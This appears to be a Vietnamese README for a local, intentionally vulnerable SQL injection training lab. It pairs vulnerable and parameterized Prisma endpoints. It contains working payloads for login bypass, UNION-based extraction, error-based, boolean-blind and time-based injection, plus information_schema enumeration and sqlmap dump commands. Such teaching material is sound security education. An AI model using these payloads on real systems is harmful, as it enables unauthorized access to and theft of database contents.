# 🧪 SQL Injection Lab

Môi trường **cố ý chứa lỗ hổng SQL injection** để tự tay khai thác và học cách
phòng chống. Dùng cho mục đích học tập trên máy của bạn.

> ⚠️ **CHỈ CHẠY LOCAL. KHÔNG DEPLOY.**
> Lab chỉ được bật khi `NODE_ENV !== "production"`. Bản chạy trên Railway đặt
> `NODE_ENV=production` nên lab **không bao giờ** hoạt động trên đó.
> Nhánh chứa lab là `lab/sqli` — **đừng merge vào `main` và đừng deploy nhánh này.**

---

## 1. Lab này an toàn tới đâu?

- Mọi đòn tấn công chỉ chạm vào 2 bảng giả: **`lab_users`** và **`lab_secrets`**.
  Hai bảng này được tự tạo và seed khi khởi động server.
- Bảng `users` thật (chứa mật khẩu đã hash), key Stripe… **không bị module lab
  đụng tới**. (Ngoại lệ: bài nâng cao ở mục 7 cố tình đọc sang bảng khác — đó là
  bài học, bạn tự quyết có làm hay không.)

Dữ liệu giả có sẵn trong `lab_users`:

| username | password          | role  |
|----------|-------------------|-------|
| admin    | `S3cr3t_admin_pw!`| admin |
| alice    | `alice123`        | user  |
| bob      | `bob123`          | user  |

Và trong `lab_secrets` (mục tiêu cho UNION):

| id | title            | flag                              |
|----|------------------|-----------------------------------|
| 1  | Internal API Key | `FLAG{union_based_sqli_pwned}`    |
| 2  | DB Root Note     | `FLAG{you_can_read_other_tables}` |

---

## 2. Bật lab

```bash
# đảm bảo đang ở nhánh lab
git checkout lab/sqli

# chạy server dev (NODE_ENV=development => lab bật)
npm run dev
```

Mở trình duyệt: **http://localhost:8080/lab/sqli**

Trang có 2 ô (Login và Search), mỗi ô có nút **❌ VULN** và **✅ SAFE** để bạn
so sánh ngay. Kết quả in ra cả **câu SQL thực tế đã chạy** và dữ liệu trả về.

---

## 3. Bản đồ endpoint

| Endpoint | Kiểu | Mô tả |
|---|---|---|
| `POST /lab/sqli/login-vuln`  | ❌ `$queryRawUnsafe` + ghép chuỗi | Đăng nhập dễ bị tấn công |
| `POST /lab/sqli/login-safe`  | ✅ `$queryRaw` tham số hóa | Đăng nhập an toàn |
| `GET  /lab/sqli/search-vuln` | ❌ `$queryRawUnsafe` + ghép chuỗi | Tìm kiếm dễ bị tấn công |
| `GET  /lab/sqli/search-safe` | ✅ `$queryRaw` tham số hóa | Tìm kiếm an toàn |

Câu SQL gốc của bản vuln:

```sql
-- login-vuln
SELECT id, username, role FROM lab_users
WHERE username = '<username>' AND password = '<password>'

-- search-vuln  (3 cột: id, username, role  -> UNION phải có 3 cột)
SELECT id, username, role FROM lab_users WHERE username LIKE '%<q>%'
```

---

## 4. Kịch bản tấn công (đã kiểm chứng chạy được)

Mỗi kịch bản làm trên **giao diện web** cho trực quan, hoặc bằng **curl** để
thấy rõ request. Sau mỗi đòn, hãy bấm nút **SAFE** với cùng payload để thấy nó
**thất bại** — đó là nửa quan trọng nhất của bài học.

### 4.1. Login bypass — bỏ qua mật khẩu bằng comment `--`

Nhập ở ô **username** (mật khẩu gõ gì cũng được):

```
admin' -- 
```

> Lưu ý: sau `--` phải có **một dấu cách** (cú pháp comment của MySQL).

SQL biến thành:
```sql
SELECT ... WHERE username = 'admin' -- ' AND password = 'saibet'
```
Phần kiểm tra mật khẩu bị biến thành comment ⇒ đăng nhập thành công với vai trò admin.

curl:
```bash
curl -s -X POST http://localhost:8080/lab/sqli/login-vuln \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' -- ","password":"saibet"}'
```

### 4.2. Tautology — `OR '1'='1'`

Nhập ở ô **username**:

```
zzz' OR '1'='1' -- 
```

SQL: `WHERE username = 'zzz' OR '1'='1' -- ...` ⇒ điều kiện luôn đúng ⇒ **trả về
toàn bộ user**.

> 🔎 **Bẫy hay gặp:** nếu bạn thử `x' OR '1'='1` mà **không** có `-- ` thì câu
> thành `username='x' OR '1'='1' AND password='y'`. Do `AND` ưu tiên hơn `OR`,
> MySQL đọc thành `username='x' OR ('1'='1' AND password='y')` ⇒ 0 dòng.
> Bài học: phải hiểu thứ tự ưu tiên toán tử; dùng `-- ` để cắt bỏ phần còn lại
> cho chắc.

### 4.3. UNION-based — trích dữ liệu bảng khác

Vào ô **Search**, nhập (câu select phải đúng **3 cột** khớp với query gốc):

```
' UNION SELECT id, flag, title FROM lab_secrets -- 
```

Kết quả: ngoài danh sách user còn kèm 2 dòng chứa `FLAG{...}` lấy từ bảng
`lab_secrets`. Đây là kỹ thuật kẻ tấn công dùng để **đọc bảng mà bình thường
không được phép thấy**.

curl:
```bash
curl -s -G http://localhost:8080/lab/sqli/search-vuln \
  --data-urlencode "q=' UNION SELECT id, flag, title FROM lab_secrets -- "
```

**Tự tìm số cột:** nếu không biết query gốc có mấy cột, kẻ tấn công dò bằng:
```
' ORDER BY 1 --        (tăng dần tới khi báo lỗi)
' ORDER BY 4 --        (lỗi => query có 3 cột)
' UNION SELECT 1,2,3 --   (thử tới khi không lỗi)
```

### 4.4. Error-based — ép lộ thông tin qua thông báo lỗi

Vào ô **Search**, nhập đúng **một dấu nháy đơn**:

```
'
```

Server trả lỗi MySQL `Code: 1064 ... error in your SQL syntax`. Thông báo lỗi
lộ ra chỗ câu lệnh bị vỡ ⇒ xác nhận có lỗ hổng và gợi ý cách khai thác.

> Bài học phụ: **đừng trả nguyên văn lỗi DB về cho client** trong app thật.

### 4.5. Boolean-based blind — khi không thấy dữ liệu trực tiếp

So sánh phản hồi của hai payload ở ô Search. Lưu ý ô Search chạy trong ngữ cảnh
`LIKE '%...%'`, nên phải dùng `%'` để thoát khỏi chuỗi LIKE và `-- ` cắt phần
đuôi `%'` còn lại:

```
a%' AND '1'='1' --     -> CÓ kết quả (điều kiện đúng)
a%' AND '1'='2' --     -> KHÔNG có kết quả (điều kiện sai)
```

> ⚠️ Nếu quên `-- ` (viết `a' AND '1'='1`), câu thành
> `... LIKE '%a' AND '1'='1%'` ⇒ vế sau so sánh `'1'='1%'` luôn **sai** ⇒ cả hai
> payload đều 0 dòng, không phân biệt được. Payload **phải khớp ngữ cảnh** nó
> được chèn vào — đây là lỗi rất hay gặp khi mới học (đã kiểm chứng khi chạy lab).

Từ "có / không có kết quả", kẻ tấn công suy ra từng bit thông tin. Ví dụ dò độ
dài mật khẩu user `admin` (đáp án đúng là 16 — `S3cr3t_admin_pw!`):

```
admin%' AND (SELECT LENGTH(password) FROM lab_users WHERE username='admin')=16 -- 
```

Thử lần lượt các số, số nào trả về CÓ kết quả thì đó là độ dài. Sau đó dò từng
ký tự bằng `SUBSTRING(password,1,1)='a'`, `='b'`, …

### 4.6. Time-based blind — khi phản hồi luôn giống nhau

Dùng `SLEEP()` để đo bằng thời gian phản hồi:

```
alice' AND SLEEP(3) -- 
```

Nếu request mất ~3 giây ⇒ điều kiện được thực thi ⇒ có lỗ hổng. curl đo thời gian:

```bash
curl -s -o /dev/null -w "%{time_total}s\n" -G \
  http://localhost:8080/lab/sqli/search-vuln \
  --data-urlencode "q=alice' AND SLEEP(3) -- "
```

---

## 5. Dùng sqlmap (tự động)

`sqlmap` giúp bạn thấy một attacker thật khai thác tới mức nào. Chạy **trỏ vào
localhost của chính bạn**:

```bash
# tìm kiếm (GET)
sqlmap -u "http://localhost:8080/lab/sqli/search-vuln?q=test" -p q --batch

# liệt kê bảng, rồi dump
sqlmap -u "http://localhost:8080/lab/sqli/search-vuln?q=test" -p q --batch --tables
sqlmap -u "http://localhost:8080/lab/sqli/search-vuln?q=test" -p q --batch -T lab_secrets --dump

# login (POST)
sqlmap -u "http://localhost:8080/lab/sqli/login-vuln" \
  --data='{"username":"admin","password":"x"}' \
  --headers="Content-Type: application/json" -p username --batch
```

---

## 6. Vì sao bản SAFE chặn được?

Bản safe dùng **tagged template** của Prisma:

```ts
await prisma.$queryRaw`
  SELECT id, username, role FROM lab_users
  WHERE username = ${username} AND password = ${password}
`;
```

Prisma **không ghép** `${username}` vào chuỗi SQL. Nó gửi câu lệnh có placeholder
`?` cùng danh sách tham số tách riêng xuống MySQL (prepared statement). Vì vậy
input `admin' -- ` được coi là **một chuỗi dữ liệu** tên người dùng, không phải
cú pháp SQL ⇒ mọi payload ở mục 4 đều vô hiệu.

**Quy tắc vàng:**

| Dùng cái này ✅ | Tránh cái này ❌ |
|---|---|
| `prisma.$queryRaw\`... ${x} ...\`` (backtick) | `prisma.$queryRawUnsafe("... " + x)` |
| `prisma.$executeRaw\`...\`` | ghép chuỗi `` `... '${x}'` `` |
| ORM: `prisma.user.findUnique({ where })` | truyền input người dùng vào `...Unsafe` |

Nếu buộc phải dùng `$queryRawUnsafe` (vd tên bảng động), thì **chỉ** cho phép
giá trị từ danh sách trắng (allow-list) do bạn kiểm soát, **không bao giờ** từ
input người dùng, và vẫn truyền giá trị dữ liệu qua tham số:

```ts
prisma.$queryRawUnsafe(`SELECT * FROM ${safeTable} WHERE id = ?`, id);
```

---

## 7. (Nâng cao, tùy chọn) Injection không bị giới hạn ở "bảng lab"

Lỗ hổng cho phép đọc **bất kỳ bảng nào** mà user DB có quyền, không chỉ
`lab_*`. Thử UNION sang bảng hệ thống để thấy phạm vi thật:

```
' UNION SELECT table_name, 2, 3 FROM information_schema.tables
  WHERE table_schema = DATABASE() -- 
```

> Payload trên liệt kê tên các bảng trong database hiện tại — minh họa vì sao
> injection nguy hiểm: không có "hàng rào" nào quanh bảng lab cả. (Nếu bạn UNION
> sang bảng `users` thật, output sẽ chứa mật khẩu đã hash của dữ liệu thật trên
> máy bạn — cân nhắc trước khi chạy.)

---

## 8. Dọn dẹp

```bash
# tắt server: Ctrl + C ở cửa sổ đang chạy npm run dev

# quay về nhánh chính, bỏ toàn bộ lab
git checkout main

# (tùy chọn) xóa 2 bảng giả khỏi DB local
#   mysql -uroot -p RentaCar -e "DROP TABLE IF EXISTS lab_users, lab_secrets;"
```

Nhánh `lab/sqli` giữ lại để học; chỉ cần **không merge, không deploy** nó.
